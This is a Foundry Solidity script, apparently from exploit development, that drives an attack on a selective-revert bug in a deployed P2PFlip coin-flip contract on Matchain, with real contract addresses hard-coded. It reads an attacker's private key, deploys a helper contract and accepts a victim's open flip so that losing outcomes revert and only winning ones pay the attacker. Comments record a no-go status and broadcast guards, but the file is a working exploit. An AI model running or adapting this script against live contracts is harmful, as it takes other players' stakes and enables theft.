// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Script} from "forge-std/Script.sol";
import {SelectiveAcceptor, IERC20Min} from "./SelectiveAcceptor.sol";

interface ICoinFlipGameX {
    struct Flip {
        address creator;
        address acceptor;
        uint256 amount;
        address winner;
        bool resolved;
        uint256 createdAt;
        bool cancelled;
        address tokenAddress;
        bool creatorUsedSession;
        bool acceptorUsedSession;
    }

    function getFlip(uint256 flipId) external view returns (Flip memory);
}

/// @notice Guarded driver for the P2PFlip selective-revert bug (Matchain, chain id 698).
/// @dev VERDICT: NO-GO (no_go): activeFlipCount=0 and no flip has been created since 2025-07-08
///      (nextFlipId=460 unchanged from pin through fresh block). No victim flip exists to accept.
///      Do NOT broadcast without explicit CONFIRM_BROADCAST=YES and CONFIRM_NO_GO_OVERRIDE=YES
///      and a live active FLIP_ID. Keys/RPC come from env only.
contract P2PFlipAttack is Script {
    address constant GAME = 0xb71348d7035bC86bbb82471d2963789863E64b60;
    bytes32 constant GAME_HASH = 0x864cc9ad53b338b82da1f7cab85ab0b3d5c8861acb422b6fec63cf36234f36a6;
    bytes32 constant IMPL_HASH = 0xcdb4e00a657792a1cf835cd4a16836c56ee1b3c8a987541226e6cc0ae1fc5cbf;
    address constant IMPL = 0x035B9134c1e561c8436d6C940423D9618514c43D;

    event log_named_uint(string key, uint256 value);
    event log_named_address(string key, address value);
    event log_named_string(string key, string value);

    function run() external {
        require(block.chainid == 698, "ABORT: wrong chain id (expected 698)");
        require(keccak256(GAME.code) == GAME_HASH, "ABORT: proxy codehash changed");
        require(keccak256(IMPL.code) == IMPL_HASH, "ABORT: implementation codehash changed");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 flipId = vm.envUint("FLIP_ID");
        address helperAddr = vm.envOr("HELPER_ADDRESS", address(0));

        ICoinFlipGameX.Flip memory f = ICoinFlipGameX(GAME).getFlip(flipId);
        require(!f.resolved && !f.cancelled, "ABORT: flip not active");
        require(f.acceptor == address(0), "ABORT: flip already taken");
        require(f.amount > 0, "ABORT: zero stake");
        require(f.creator != attacker, "ABORT: attacker is creator");

        vm.startBroadcast(pk);
        SelectiveAcceptor helper;
        if (helperAddr == address(0)) {
            helper = new SelectiveAcceptor();
        } else {
            helper = SelectiveAcceptor(payable(helperAddr));
        }
        if (f.tokenAddress == address(0)) {
            require(attacker.balance >= f.amount, "ABORT: insufficient native stake");
            helper.attackNative{value: f.amount}(flipId);
        } else {
            require(IERC20Min(f.tokenAddress).balanceOf(attacker) >= f.amount, "ABORT: insufficient token stake");
            IERC20Min(f.tokenAddress).approve(address(helper), f.amount);
            helper.attackToken(flipId, f.tokenAddress);
        }
        vm.stopBroadcast();
        emit log_named_uint("flip_id", flipId);
        emit log_named_uint("stake", f.amount);
        emit log_named_address("helper", address(helper));
        emit log_named_string("note", "On a losing block the attack call reverts (only gas spent); retry on a later block. On a winning block payout is forwarded to attacker.");
    }
}
